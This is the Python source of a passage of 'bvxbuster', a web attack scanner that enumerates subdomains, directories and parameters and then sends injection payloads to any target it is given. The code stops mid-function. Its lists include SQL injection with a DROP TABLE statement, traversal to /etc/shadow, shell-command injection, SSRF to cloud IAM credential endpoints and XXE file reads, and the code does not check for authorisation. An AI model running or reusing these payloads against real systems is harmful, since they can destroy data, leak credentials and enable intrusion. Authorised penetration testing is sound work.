#!/usr/bin/env python3

import argparse
import concurrent.futures
import random
import re
import socket
import string
import sys
import time
from datetime import datetime
from urllib.parse import urlparse, parse_qs

import requests
import urllib3
from colorama import Fore, Style, init

init(autoreset=True)
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

DEFAULT_MATCH_CODES = {200, 204, 301, 302, 303, 307, 308, 401, 403, 405}
DEFAULT_UA = "bvxbuster/1.0"

# ENHANCED: More SQL injection payloads and patterns
SQLI_PAYLOADS = [
    "'", "\"", "' OR '1'='1", "' OR '1'='2", "1' AND '1'='1", "1' AND '1'='2",
    "' UNION SELECT NULL--", "' UNION SELECT NULL,NULL--", "' UNION SELECT 1,2,3--",
    "' AND SLEEP(5)--", "' OR SLEEP(5)--", "' WAITFOR DELAY '0:0:5'--",
    "' OR 1=1--", "' OR 1=1#", "' OR 1=1/*", "'; DROP TABLE users--",
    "' AND 1=CONVERT(int, @@version)--", "' AND 1=(SELECT TOP 1 name FROM sysobjects)--",
    "admin'--", "1' OR '1'='1", "1' AND '1'='1", "1' OR '1'='1'#",
]
SQL_ERROR_PATTERNS = [
    r"sql syntax", r"mysql_fetch", r"unclosed quotation mark", r"quoted string not properly terminated",
    r"sqlite3\.OperationalError", r"SQLSTATE\[", r"PostgreSQL.*ERROR", r"Warning.*mysql_",
    r"valid MySQL result", r"OLE DB.*SQL Server", r"ORA-\d{5}", r"Microsoft SQL Native Client error",
    r"com\.mysql\.jdbc\.exceptions", r"pg_query\(\)", r"Npgsql\.", r"System\.Data\.SqlClient",
    r"you have an error in your sql syntax", r"check the manual that corresponds to your MySQL server",
    r"unclosed quotation mark before", r"quoted string not properly terminated",
    r"division by zero", r"SQL command not properly ended",
]

# ENHANCED: More XSS patterns and payloads
XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "javascript:alert(1)",
    "<body onload=alert(1)>",
    "<input onfocus=alert(1) autofocus>",
    "<details open ontoggle=alert(1)>",
    "<marquee onstart=alert(1)>",
    "<iframe src=javascript:alert(1)>",
    "'><script>alert(1)</script>",
    "\"><script>alert(1)</script>",
    "><script>alert(1)</script>",
    "';alert(1)//",
    "\";alert(1)//",
    "</script><script>alert(1)</script>",
]

# ENHANCED: More LFI/RFI patterns
LFI_PAYLOADS = [
    "../../../etc/passwd",
    "../../../../etc/passwd",
    "../../../../../etc/passwd",
    "../../../../../../etc/passwd",
    "../../../etc/shadow",
    "../../../../etc/shadow",
    "../../../windows/win.ini",
    "../../../../windows/win.ini",
    "php://filter/convert.base64-encode/resource=index.php",
    "php://filter/convert.base64-encode/resource=config.php",
    "file:///etc/passwd",
    "file:///etc/shadow",
    "../../../proc/self/environ",
    "../../../../proc/self/environ",
    "/etc/passwd",
    "/etc/shadow",
    "C:\\Windows\\System32\\drivers\\etc\\hosts",
]

# ENHANCED: More command injection payloads
CMD_PAYLOADS = [
    "; ls", "; dir", "; whoami", "; id", "; pwd", "; echo test",
    "| ls", "| dir", "| whoami", "| id", "| pwd",
    "& ls", "& dir", "& whoami", "& id",
    "`ls`", "`whoami`", "`id`",
    "$(ls)", "$(whoami)", "$(id)",
    "; cat /etc/passwd", "; type C:\\Windows\\win.ini",
    "| cat /etc/passwd", "| type C:\\Windows\\win.ini",
]

# ENHANCED: More SSRF payloads
SSRF_PAYLOADS = [
    "http://localhost",
    "http://127.0.0.1",
    "http://127.0.0.1:8080",
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/user-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://169.254.169.254/latest/meta-data/local-ipv4",
    "http://169.254.169.254/latest/meta-data/public-ipv4",
    "http://169.254.169.254/latest/meta-data/hostname",
    "http://169.254.169.254/latest/meta-data/instance-id",
    "http://169.254.169.254/latest/meta-data/ami-id",
]

# ENHANCED: More NoSQL payloads
NOSQL_PAYLOADS = [
    "{\"$ne\": null}",
    "{\"$gt\": \"\"}",
    "{\"$or\": [{}, {}]}",
    "{\"$where\": \"1==1\"}",
    "{\"$regex\": \".*\"}",
    "{\"$in\": []}",
    "{\"$nin\": []}",
    "{\"$exists\": true}",
]

# ENHANCED: More XXE payloads
XXE_PAYLOADS = [
    "<!DOCTYPE root [<!ENTITY test SYSTEM 'file:///etc/passwd'>]>",
    "<!DOCTYPE root [<!ENTITY test SYSTEM 'file:///etc/shadow'>]>",
    "<!DOCTYPE root [<!ENTITY test SYSTEM 'http://localhost:8080/xxe'>]>",
    "<!DOCTYPE root [<!ENTITY test SYSTEM 'php://filter/convert.base64-encode/resource=index.php'>]>",
]

SECURITY_HEADERS = [
    "X-Frame-Options", "Content-Security-Policy", "Strict-Transport-Security", "X-Content-Type-Options",
    "Referrer-Policy", "Permissions-Policy", "X-XSS-Protection",
]
DANGEROUS_METHODS = {"PUT", "DELETE", "TRACE", "CONNECT", "OPTIONS", "PATCH"}
DIR_LISTING_MARKERS = [r"index of /", r"<title>directory listing for", r"parent directory</a>", r"<h1>Index of"]

# ENHANCED: More sensitive data patterns
SENSITIVE_PATTERNS = [
    r"(?i)api[_-]?key\s*[:=]\s*['\"]?[\w-]+",
    r"(?i)secret\s*[:=]\s*['\"]?[\w-]+",
    r"(?i)token\s*[:=]\s*['\"]?[\w-]+",
    r"(?i)password\s*[:=]\s*['\"]?[\w-]+",
    r"(?i)username\s*[:=]\s*['\"]?[\w-]+",
    r"(?i)email\s*[:=]\s*['\"]?[\w@.-]+",
    r"aws[_-]?access[_-]?key",
    r"aws[_-]?secret[_-]?key",
    r"sk-[a-zA-Z0-9]{32,}",
    r"pk_[a-zA-Z0-9]{32,}",
    r"-----BEGIN.*PRIVATE KEY",
    r"-----BEGIN.*RSA PRIVATE KEY",
    r"-----BEGIN.*DSA PRIVATE KEY",
    r"-----BEGIN.*EC PRIVATE KEY",
]


def banner():
    print(f"""{Fore.CYAN}{Style.BRIGHT}
██████╗ ██╗   ██╗██╗  ██╗██████╗ ██╗   ██╗███████╗████████╗███████╗██████╗ 
██╔══██╗██║   ██║╚██╗██╔╝██╔══██╗██║   ██║██╔════╝╚══██╔══╝██╔════╝██╔══██╗
██████╔╝██║   ██║ ╚███╔╝ ██████╔╝██║   ██║███████╗   ██║   █████╗  ██████╔╝
██╔══██╗╚██╗ ██╔╝ ██╔██╗ ██╔══██╗██║   ██║╚════██║   ██║   ██╔══╝  ██╔══██╗
██████╔╝ ╚████╔╝ ██╔╝ ██╗██████╔╝╚██████╔╝███████║   ██║   ███████╗██║  ██║
╚═════╝   ╚═══╝  ╚═╝  ╚═╝╚═════╝  ╚═════╝ ╚══════╝   ╚═╝   ╚══════╝╚═╝  ╚═╝
{Style.RESET_ALL}{Fore.YELLOW}{Style.BRIGHT}
    {Fore.CYAN}Created By : {Fore.YELLOW}{Fore.RED}ZODiAK{Fore.YELLOW}
    {Fore.RED}Follow Me : {Fore.YELLOW}{Fore.CYAN}https://e4h-portfolio.kesug.com{Fore.YELLOW}
    {Fore.CYAN}BVxBuster Top Scannig Tool ..{Fore.YELLOW}
    {Fore.RED}If You want to edit on this tool , noproblem but Tell me After Ending from your edite , Thanks :){Fore.YELLOW}
{Style.RESET_ALL}""")


def load_wordlist(path):
    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            raw = [line.strip() for line in f if line.strip() and not line.startswith("#")]
    except FileNotFoundError:
        print(f"{Fore.RED}[!] Wordlist not found: {path}")
        sys.exit(1)
    seen = set()
    deduped = []
    for word in raw:
        if word not in seen:
            seen.add(word)
            deduped.append(word)
    skipped = len(raw) - len(deduped)
    if skipped:
        print(f"{Fore.YELLOW}[*] Removed {skipped} duplicate entr{'y' if skipped == 1 else 'ies'} from {path}")
    return deduped


def extract_domain(url):
    parsed = urlparse(url if "://" in url else f"//{url}", scheme="")
    return parsed.netloc or parsed.path


def split_host_port(netloc):
    """Splits a netloc like 'host:port' or 'user@host:port' into (host, port_or_None)."""
    if "@" in netloc:
        netloc = netloc.split("@", 1)[1]
    if netloc.startswith("["):  # bare-bones IPv6 literal handling
        return netloc, None
    if ":" in netloc:
        host, port = netloc.rsplit(":", 1)
        if port.isdigit():
            return host, port
    return netloc, None


def resolve_ip(domain):
    try:
        return socket.gethostbyname(domain)
    except socket.gaierror:
        return None


def random_marker():
    return "bvx" + "".join(random.choices(string.ascii_lowercase, k=6))


def build_baseline_template(words_a, words_b):
    """Compares two 'default/unknown host' samples word-by-word. Positions that matched in
    both samples are kept as fixed reference points; positions that differed (e.g. a CSRF
    token or timestamp) are marked as variable and ignored in future comparisons. Returns
    None if the two samples don't even have the same word count - that means the default
    page itself is too unstable to build a reliable template from."""
    if len(words_a) != len(words_b):
        return None
    return [a if a == b else None for a, b in zip(words_a, words_b)]


def matches_baseline(code, word_list, baseline):
    """A response is 'the same as the default/unknown-host response' if the status matches
    and every position that was stable across the two baseline samples still matches here.
    Positions that were already known to vary (dynamic tokens) are ignored. This is more
    reliable than comparing raw byte size (broken by token-length jitter) or word count alone
    (two genuinely different pages can coincidentally have the same word count)."""
    if not baseline:
        return False
    base_code, template = baseline
    if code != base_code or template is None:
        return False
    if len(word_list) != len(template):
        return False
    return all(expected is None or actual == expected for actual, expected in zip(word_list, template))


def print_hit(status, size, target, extra=""):
    color = Fore.GREEN if status < 300 else Fore.YELLOW if status < 400 else Fore.MAGENTA if status < 500 else Fore.RED
    print(f"{color}[{status}]{Style.RESET_ALL} {Fore.CYAN}size={size:<8}{Style.RESET_ALL} {target} {extra}")


def print_vuln(vtype, target, extra=""):
    severity_colors = {
        "SQLI": Fore.RED + Style.BRIGHT,
        "XSS": Fore.RED + Style.BRIGHT,
        "LFI": Fore.RED + Style.BRIGHT,
        "RFI": Fore.RED + Style.BRIGHT,
        "RCE": Fore.RED + Style.BRIGHT,
        "CMD": Fore.RED + Style.BRIGHT,
        "SSRF": Fore.RED + Style.BRIGHT,
        "XXE": Fore.RED + Style.BRIGHT,
        "NOSQL": Fore.RED + Style.BRIGHT,
        "SENSITIVE": Fore.YELLOW + Style.BRIGHT,
        "REDIRECT": Fore.YELLOW,
        "CORS": Fore.YELLOW,
        "HEADERS": Fore.MAGENTA,
        "COOKIE": Fore.MAGENTA,
        "METHODS": Fore.MAGENTA,
        "DIRLISTING": Fore.MAGENTA,
    }
    color = severity_colors.get(vtype, Fore.RED + Style.BRIGHT)
    print(f"{color}[VULN:{vtype}]{Style.RESET_ALL} {target} {extra}")


class ResultWriter:
    """Collects results from all modes and writes them to a single combined output file.
    Deduplicates entries so the same finding is never printed or saved more than once,
    even if it's rediscovered from a different code path (e.g. chained vhost scans)."""

    def __init__(self, outfile):
        self.outfile = outfile
        self.sections = {}
        self._seen = set()
        self.summary = {
            "SUBDOMAIN": 0,
            "DIRECTORY": 0,
            "PARAMETER": 0,
            "VULNERABILITIES": 0,
            "SECURITY-HEADERS": 0
        }

    def add(self, section, line, key=None):
        """Returns True if the entry was new and got added, False if it was a duplicate."""
        if key is None:
            dedup_key = (section, line)
        else:
            dedup_key = (section, key)
            
        if dedup_key in self._seen:
            return False
            
        self._seen.add(dedup_key)
        self.sections.setdefault(section, []).append(line)
        
        if section in self.summary:
            self.summary[section] += 1
            
        return True

    def flush(self):
        total = 0
        order = ["SUBDOMAIN", "DIRECTORY", "PARAMETER", "VULNERABILITIES", "SECURITY-HEADERS"]
        keys = order + [k for k in self.sections if k not in order]
        
        with open(self.outfile, "w", encoding="utf-8") as f:
            f.write("#" + "=" * 80 + "\n")
            f.write(f"# bvxbuster Scan Report\n")
            f.write(f"# Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write("#" + "=" * 80 + "\n\n")
            
            for section in keys:
                lines = self.sections.get(section)
                if not lines:
                    continue
                    
                f.write(f"\n## {section} ({len(lines)} found)\n")
                f.write("-" * 60 + "\n")
                
                if section == "SUBDOMAIN":
                    sorted_lines = sorted(lines, key=lambda x: self._sort_key_subdomain(x))
                elif section == "DIRECTORY":
                    sorted_lines = sorted(lines, key=lambda x: self._sort_key_directory(x))
                elif section == "PARAMETER":
                    sorted_lines = sorted(lines, key=lambda x: self._sort_key_parameter(x))
                elif section == "VULNERABILITIES":
                    sorted_lines = sorted(lines, key=lambda x: self._sort_key_vulnerability(x))
                else:
                    sorted_lines = sorted(lines)
                
                for line in sorted_lines:
                    f.write(f"  {line}\n")
                
                total += len(lines)
            
            f.write("\n" + "=" * 80 + "\n")
            f.write("SUMMARY\n")
            f.write("=" * 80 + "\n\n")
            f.write(f"  Subdomains Found:    {self.summary.get('SUBDOMAIN', 0)}\n")
            f.write(f"  Directories Found:   {self.summary.get('DIRECTORY', 0)}\n")
            f.write(f"  Parameters Found:    {self.summary.get('PARAMETER', 0)}\n")
            f.write(f"  Vulnerabilities:     {self.summary.get('VULNERABILITIES', 0)}\n")
            f.write(f"  Security Headers:    {self.summary.get('SECURITY-HEADERS', 0)}\n")
            f.write(f"  Total Unique Items:  {total}\n")
            
        print(f"\n{Fore.GREEN}[+] All results saved to {self.outfile}")
        print(f"{Fore.CYAN}[*] Unique entries: {total} (duplicates filtered out)")
        print(f"{Fore.CYAN}[*] Subdomains: {self.summary.get('SUBDOMAIN', 0)}")
        print(f"{Fore.CYAN}[*] Directories: {self.summary.get('DIRECTORY', 0)}")
        print(f"{Fore.CYAN}[*] Parameters: {self.summary.get('PARAMETER', 0)}")
        print(f"{Fore.CYAN}[*] Vulnerabilities: {self.summary.get('VULNERABILITIES', 0)}")

    def _sort_key_subdomain(self, line):
        match = re.search(r'status=(\d+|\w+)', line)
        if match:
            status = match.group(1)
            if status.isdigit():
                return (0, int(status))
            return (1, status)
        return (2, line)

    def _sort_key_directory(self, line):
        match = re.search(r'status=(\d+)', line)
        if match:
            return (0, int(match.group(1)))
        return (1, line)

    def _sort_key_parameter(self, line):
        match = re.search(r'status=(\d+)', line)
        if match:
            return (0, int(match.group(1)))
        return (1, line)

    def _sort_key_vulnerability(self, line):
        severity_order = {
            'SQL Injection': 0,
            'Command Injection': 1,
            'RCE': 2,
            'LFI': 3,
            'SSRF': 4,
            'XSS': 5,
            'NoSQL': 6,
            'Sensitive Data': 7,
            'Open Redirect': 8,
            'CORS': 9,
            'Missing security headers': 10,
            'Insecure Cookie': 11,
            'Directory Listing': 12,
            'Dangerous HTTP methods': 13,
        }
        for key, value in severity_order.items():
            if key in line:
                return value
        return 99


def req_headers(host_header=None):
    return {"Host": host_header} if host_header else None


# ---------------- SUBDOMAIN / VHOST FUZZING ----------------

def vhost_probe(ip, scheme, host_header, timeout, session, port=None):
    port_suffix = f":{port}" if port else ""
    url = f"{scheme}://{ip}{port_suffix}/"
    host_value = f"{host_header}{port_suffix}" if port else host_header
    try:
        r = session.get(url, timeout=timeout, verify=False, allow_redirects=True, headers=req_headers(host_value))
        return r.status_code, len(r.content), r.text.split()
    except requests.RequestException:
        return None


def check_subdomain(sub, domain, base_ip, scheme, timeout, match_codes, session, resolve_only, vhost_baseline, port=None):
    fqdn = f"{sub}.{domain}"
    port_suffix = f":{port}" if port else ""

    try:
        socket.gethostbyname(fqdn)
        real_dns = True
    except socket.gaierror:
        real_dns = False

    if real_dns:
        if resolve_only:
            return {"display": fqdn, "status": "RESOLVED", "size": 0, "base_url": None, "host_header": None}
        url = f"{scheme}://{fqdn}{port_suffix}"
        try:
            r = session.get(url, timeout=timeout, verify=False, allow_redirects=True)
            code, size, word_list = r.status_code, len(r.content), r.text.split()
        except requests.RequestException:
            return {"display": fqdn, "status": "NO_HTTP", "size": 0, "base_url": None, "host_header": None}
        if match_codes and code not in match_codes:
            return None
        if matches_baseline(code, word_list, vhost_baseline):
            return None
        return {"display": fqdn, "status": code, "size": size, "base_url": url, "host_header": None}

    if resolve_only or not base_ip:
        return None
    probe = vhost_probe(base_ip, scheme, fqdn, timeout, session, port=port)
    if not probe:
        return None
    code, size, word_list = probe
    if matches_baseline(code, word_list, vhost_baseline):
        return None
    if match_codes and code not in match_codes:
        return None
    return {"display": fqdn, "status": code, "size": size,
            "base_url": f"{scheme}://{base_ip}{port_suffix}", "host_header": fqdn}


def run_subdomain_scan(args, writer):
    netloc = extract_domain(args.url)
    domain, port = split_host_port(netloc)
    words = load_wordlist(args.subdomain)
    match_codes = args.status_codes_set if not args.resolve_only else None

    session = requests.Session()
    session.headers.update({"User-Agent": DEFAULT_UA})

    base_ip = None
    vhost_baseline = None
    if not args.resolve_only:
        base_ip = resolve_ip(domain)
        if base_ip:
            probe1 = vhost_probe(base_ip, args.scheme, f"{random_marker()}.{domain}", args.timeout, session, port=port)
            probe2 = vhost_probe(base_ip, args.scheme, f"{random_marker()}.{domain}", args.timeout, session, port=port)
            if probe1 and probe2:
                if probe1[0] == probe2[0]:
                    template = build_baseline_template(probe1[2], probe2[2])
                    if template is None:
                        print(f"{Fore.YELLOW}[!] [SUBDOMAIN] the default/unknown-host response isn't stable "
                              f"between requests (word count changed) - baseline filtering disabled, "
                              f"double-check any hits manually")
                    vhost_baseline = (probe1[0], template)
                else:
                    print(f"{Fore.YELLOW}[!] [SUBDOMAIN] the default/unknown-host response returned different "
                          f"status codes between requests ({probe1[0]} vs {probe2[0]}) - baseline filtering "
                          f"disabled, double-check any hits manually")
                    vhost_baseline = (probe1[0], None)
            elif probe1 or probe2:
                only = probe1 or probe2
                vhost_baseline = (only[0], None)

    print(f"{Fore.CYAN}[*] [SUBDOMAIN] domain={domain} wordlist_size={len(words)} "
          f"mode={'resolve-only' if args.resolve_only else 'DNS + vhost fallback'}")
    if base_ip:
        print(f"{Fore.CYAN}[*] [SUBDOMAIN] base IP resolved: {base_ip} "
              f"(used for Host-header vhost probing when DNS has no record)")
    elif not args.resolve_only:
        print(f"{Fore.YELLOW}[!] [SUBDOMAIN] could not resolve {domain} to an IP - vhost fallback disabled, "
              f"only real DNS subdomains will be found")

    live_targets = []
    start = time.time()
    found = 0
    with concurrent.futures.ThreadPoolExecutor(max_workers=args.threads) as pool:
        futures = [
            pool.submit(check_subdomain, w, domain, base_ip, args.scheme, args.timeout,
                        match_codes, session, args.resolve_only, vhost_baseline, port)
            for w in words
        ]
        try:
            for fut in concurrent.futures.as_completed(futures):
                res = fut.result()
                if not res:
                    continue
                is_new = writer.add("SUBDOMAIN", f"{res['display']} | status={res['status']} | size={res['size']}",
                                     key=res["display"])
                if not is_new:
                    continue
                found += 1
                if isinstance(res["status"], int):
                    extra = "(vhost, no public DNS)" if res["host_header"] else ""
                    print_hit(res["status"], res["size"], res["display"], extra=extra)
                    if res["base_url"]:
                        live_targets.append(res)
                else:
                    print(f"{Fore.GREEN}[FOUND]{Style.RESET_ALL} {res['display']} -> {res['status']}")
        except KeyboardInterrupt:
            print(f"\n{Fore.RED}[!] Ctrl+C - cancelling remaining subdomain checks...")
            for f in futures:
                f.cancel()
            raise

    print(f"{Fore.CYAN}[*] [SUBDOMAIN] done in {time.time() - start:.2f}s | {found} found, "
          f"{len(live_targets)} live over HTTP\n")
    return live_targets


# ---------------- DIRECTORY FUZZING ----------------

def check_path(word, base_url, ext, timeout, match_codes, session, method, host_header=None):
    paths = [word] if not ext else [word] + [f"{word}.{e.strip('.')}" for e in ext]
    hits = []
    for p in paths:
        url = f"{base_url.rstrip('/')}/{p.lstrip('/')}"
        try:
            r = session.request(method, url, timeout=timeout, verify=False, allow_redirects=False,
                                 headers=req_headers(host_header))
            code = r.status_code
            if match_codes and code not in match_codes:
                continue
            is_listing = code == 200 and any(re.search(pat, r.text, re.IGNORECASE) for pat in DIR_LISTING_MARKERS)
            hits.append((url, code, len(r.content), is_listing))
        except requests.RequestException:
            continue
    return hits


def run_dir_scan(args, writer, base_url=None, label=None, host_header=None):
    base_url = base_url or args.url
    tag = label or base_url
    words = load_wordlist(args.wordlist)
    match_codes = args.status_codes_set
    ext = args.extensions or []

    print(f"{Fore.CYAN}[*] [DIRECTORY] target={tag} wordlist_size={len(words)} extensions={ext or 'none'}")

    session = requests.Session()
    session.headers.update({"User-Agent": DEFAULT_UA})

    start = time.time()
    found = 0
    found_urls = []
    with concurrent.futures.ThreadPoolExecutor(max_workers=args.threads) as pool:
        futures = [
            pool.submit(check_path, w, base_url, ext, args.timeout, match_codes, session, args.method, host_header)
            for w in words
        ]
        try:
            for fut in concurrent.futures.as_completed(futures):
                for url, code, size, is_listing in fut.result():
                    is_new = writer.add("DIRECTORY", f"{url} | status={code} | size={size} | source={tag}", key=url)
                    if is_new:
                        found += 1
                        print_hit(code, size, url)
                        found_urls.append(url)
                    if is_listing:
                        finding = f"Directory Listing Enabled | url={url}"
                        if writer.add("VULNERABILITIES", finding, key=("DIRLISTING", url)):
                            print_vuln("DIRLISTING", url, finding)
        except KeyboardInterrupt:
            print(f"\n{Fore.RED}[!] Ctrl+C - cancelling remaining directory checks...")
            for f in futures:
                f.cancel()
            raise

    print(f"{Fore.CYAN}[*] [DIRECTORY] done in {time.time() - start:.2f}s | {found} found on {tag}\n")
    return found_urls


# ---------------- PARAMETER FUZZING ----------------

def check_param(param, base_url, timeout, session, baseline_status, baseline_len, method, host_header=None):
    sep = "&" if "?" in base_url else "?"
    url = f"{base_url}{sep}{param}=bvx_test"
    try:
        if method == "GET":
            r = session.get(url, timeout=timeout, verify=False, allow_redirects=True, headers=req_headers(host_header))
        else:
            r = session.post(base_url, data={param: "bvx_test"}, timeout=timeout, verify=False,
                              allow_redirects=True, headers=req_headers(host_header))
        code = r.status_code
        length = len(r.content)
        if code != baseline_status or length != baseline_len:
            return (param, code, length)
    except requests.RequestException:
        return None
    return None


def run_param_scan(args, writer, base_url=None, label=None, host_header=None):
    base_url = base_url or args.url
    tag = label or base_url
    words = load_wordlist(args.parameter)
    match_codes = args.status_codes_set

    session = requests.Session()
    session.headers.update({"User-Agent": DEFAULT_UA})

    try:
        base = session.get(base_url, timeout=args.timeout, verify=False, allow_redirects=True,
                            headers=req_headers(host_header))
        baseline_status, baseline_len = base.status_code, len(base.content)
    except requests.RequestException as e:
        print(f"{Fore.RED}[!] [PARAMETER] could not reach {tag} for baseline: {e}\n")
        return []

    print(f"{Fore.CYAN}[*] [PARAMETER] target={tag} param_list_size={len(words)} "
          f"baseline=status:{baseline_status},size:{baseline_len}")

    start = time.time()
    found = 0
    interesting_params = []
    with concurrent.futures.ThreadPoolExecutor(max_workers=args.threads) as pool:
        futures = [
            pool.submit(check_param, p, base_url, args.timeout, session, baseline_status, baseline_len,
                        args.method, host_header)
            for p in words
        ]
        try:
            for fut in concurrent.futures.as_completed(futures):
                res = fut.result()
                if not res:
                    continue
                param, code, size = res
                if match_codes and code not in match_codes:
                    continue
                is_new = writer.add("PARAMETER", f"param={param} | status={code} | size={size} | source={tag}",
                                     key=(base_url, host_header, param))
                if not is_new:
                    continue
                found += 1
                print_hit(code, size, base_url, extra=f"param={param}")
                interesting_params.append(param)
        except KeyboardInterrupt:
            print(f"\n{Fore.RED}[!] Ctrl+C - cancelling remaining parameter checks...")
            for f in futures:
                f.cancel()
            raise

    print(f"{Fore.CYAN}[*] [PARAMETER] done in {time.time() - start:.2f}s | {found} found on {tag}\n")
    return interesting_params


# ---------------- ENHANCED OWASP-STYLE VULN CHECKS ----------------

def test_sqli(base_url, param, method, session, timeout, host_header=None):
    findings = []
    baseline_true = baseline_false = None
    
    for payload in SQLI_PAYLOADS:
        sep = "&" if "?" in base_url else "?"
        try:
            if method == "GET":
                r = session.get(f"{base_url}{sep}{param}={payload}", timeout=timeout, verify=False,
                                 headers=req_headers(host_header))
            else:
                r = session.post(base_url, data={param: payload}, timeout=timeout, verify=False,
                                  headers=req_headers(host_header))
        except requests.RequestException:
            continue
        body = r.text.lower()
        
        for pattern in SQL_ERROR_PATTERNS:
            if re.search(pattern, body, re.IGNORECASE):
                findings.append((f"SQL Injection (error-based) | param={param} | payload={payload[:30]}... | "
                                  f"url={base_url}", ("SQLI", base_url, param)))
                return findings
        
        if "'1'='1" in payload and "'1'='2" not in payload:
            baseline_true = (r.status_code, len(r.content))
        if "1'='2" in payload:
            baseline_false = (r.status_code, len(r.content))
            
    if baseline_true and baseline_false and baseline_true != baseline_false:
        findings.append((f"SQL Injection (boolean-based) | param={param} | true/false responses differ | "
                          f"url={base_url}", ("SQLI-BOOL", base_url, param)))
    
    for payload in ["' AND SLEEP(5)--", "' OR SLEEP(5)--", "' WAITFOR DELAY '0:0:5'--"]:
        sep = "&" if "?" in base_url else "?"
        try:
            start_time = time.time()
            if method == "GET":
                r = session.get(f"{base_url}{sep}{param}={payload}", timeout=timeout+3, verify=False,
                                 headers=req_headers(host_header))
            else:
                r = session.post(base_url, data={param: payload}, timeout=timeout+3, verify=False,
                                  headers=req_headers(host_header))
            elapsed = time.time() - start_time
            if elapsed > timeout:
                findings.append((f"SQL Injection (time-based) | param={param} | payload={payload} | "
                                  f"delay={elapsed:.2f}s | url={base_url}", ("SQLI-TIME", base_url, param)))
                return findings
        except:
            pass
            
    return findings


def test_xss(base_url, param, method, session, timeout, host_header=None):
    findings = []
    
    for payload in XSS_PAYLOADS:
        sep = "&" if "?" in base_url else "?"
        try:
            if method == "GET":
                r = session.get(f"{base_url}{sep}{param}={payload}", timeout=timeout, verify=False,
                                 headers=req_headers(host_header))
            else:
                r = session.post(base_url, data={param: payload}, timeout=timeout, verify=False,
                                  headers=req_headers(host_header))
        except requests.RequestException:
            continue
            
        if payload in r.text:
            findings.append((f"Reflected XSS | param={param} | payload={payload[:30]}... | url={base_url}",
                             ("XSS", base_url, param)))
            return findings
            
    return findings


def test_lfi_rfi(base_url, param, method, session, timeout, host_header=None):
    findings = []
    
    for payload in LFI_PAYLOADS:
        sep = "&" if "?" in base_url else "?"
        try:
            if method == "GET":
                r = session.get(f"{base_url}{sep}{param}={payload}", timeout=timeout, verify=False,
                                 headers=req_headers(host_header))
            else:
                r = session.post(base_url, data={param: payload}, timeout=timeout, verify=False,
                                  headers=req_headers(host_header))
        except requests.RequestException:
            continue
            
        if any(indicators in r.text.lower() for indicators in ['root:', 'daemon:', 'bin:', 'sys:', 'adm:']):
            findings.append((f"LFI - Local File Inclusion | param={param} | payload={payload} | url={base_url}",
                             ("LFI", base_url, param)))
            return findings
            
    return findings


def test_command_injection(base_url, param, method, session, timeout, host_header=None):
    findings = []
    
    for payload in CMD_PAYLOADS:
        sep = "&" if "?" in base_url else "?"
        try:
            if method == "GET":
                r = session.get(f"{base_url}{sep}{param}={payload}", timeout=timeout, verify=False,
                                 headers=req_headers(host_header))
            else:
                r = session.post(base_url, data={param: payload}, timeout=timeout, verify=False,
                                  headers=req_headers(host_header))
        except requests.RequestException:
            continue
            
        if any(indicators in r.text.lower() for indicators in ['root:', 'uid=', 'gid=', 'groups=', 'windows', 'nt']):
            findings.append((f"Command Injection | param={param} | payload={payload} | url={base_url}",
                             ("CMD", base_url, param)))
            return findings
            
    return findings


def test_ssrf(base_url, param, method, session, timeout, host_header=None):
    findings = []
    
    for payload in SSRF_PAYLOADS:
        sep = "&" if "?" in base_url else "?"
        try:
            if method == "GET":
                r = session.get(f"{base_url}{sep}{param}={payload}", timeout=timeout, verify=False,
                                 headers=req_headers(host_header))
            else:
                r = session.post(base_url, data={param: payload}, timeout=timeout, verify=False,
                                  headers=req_headers(host_header))
        except requests.RequestException:
            continue
            
        if any(indicators in r.text.lower() for indicators in ['instance-id', 'ami-id', 'local-ipv4', 'metadata']):
            findings.append((f"SSRF - Server Side Request Forgery | param={param} | payload={payload} | url={base_url}",
                             ("SSRF", base_url, param)))
            return findings
            
    return findings


def test_nosql_injection(base_url, param, method, session, timeout, host_header=None):
    findings = []
    
    for payload in NOSQL_PAYLOADS:
        sep = "&" if "?" in base_url else "?"
        try:
            if method == "GET":
                r = session.get(f"{base_url}{sep}{param}={payload}", timeout=timeout, verify=False,
                                 headers=req_headers(host_header))
            else:
                r = session.post(base_url, data={param: payload}, timeout=timeout, verify=False,
                                  headers=req_headers(host_header))
        except requests.RequestException:
            continue
            
        if r.status_code == 200 and len(r.content) != 0:
            findings.append((f"NoSQL Injection | param={param} | payload={payload} | url={base_url}",
                             ("NOSQL", base_url, param)))
            return findings
            
    return findings


def test_open_redirect(base_url, param, method, session, timeout, host_header=None):
    evil = "https://bvx-redirect-test.evil"
    sep = "&" if "?" in base_url else "?"
    try:
        if method == "GET":
            r = session.get(f"{base_url}{sep}{param}={evil}", timeout=timeout, verify=False,
                             allow_redirects=False, headers=req_headers(host_header))
        else:
            r = session.post(base_url, data={param: evil}, timeout=timeout, verify=False,
                              allow_redirects=False, headers=req_headers(host_header))
    except requests.RequestException:
        return []
    location = r.headers.get("Location", "")
    if r.status_code in (301, 302, 303, 307, 308) and "bvx-redirect-test.evil" in location:
        return [(f"Open Redirect | param={param} | redirected to attacker domain | url={base_url}",
                 ("REDIRECT", base_url, param))]
    return []


def test_sensitive_data(base_url, session, timeout, host_header=None):
    findings = []
    try:
        r = session.get(base_url, timeout=timeout, verify=False, allow_redirects=True,
                         headers=req_headers(host_header))
    except requests.RequestException:
        return []
    
    for pattern in SENSITIVE_PATTERNS:
        matches = re.finditer(pattern, r.text, re.IGNORECASE)
        for match in matches:
            findings.append((f"Sensitive Data Exposure | matched: {match.group(0)[:50]} | url={base_url}",
                             ("SENSITIVE", base_url)))
            break
            
    return findings


def check_security_headers(base_url, session, timeout, host_header=None):
    try:
        r = session.get(base_url, timeout=timeout, verify=False, allow_redirects=True,
                         headers=req_headers(host_header))
    except requests.RequestException:
        return []
    missing = [h for h in SECURITY_HEADERS if h not in r.headers]
    if not missing:
        return []
    return [(f"Missing security headers | {', '.join(missing)} | url={base_url}",
             ("HEADERS", base_url))]


def check_cookies(base_url, session, timeout, host_header=None):
    try:
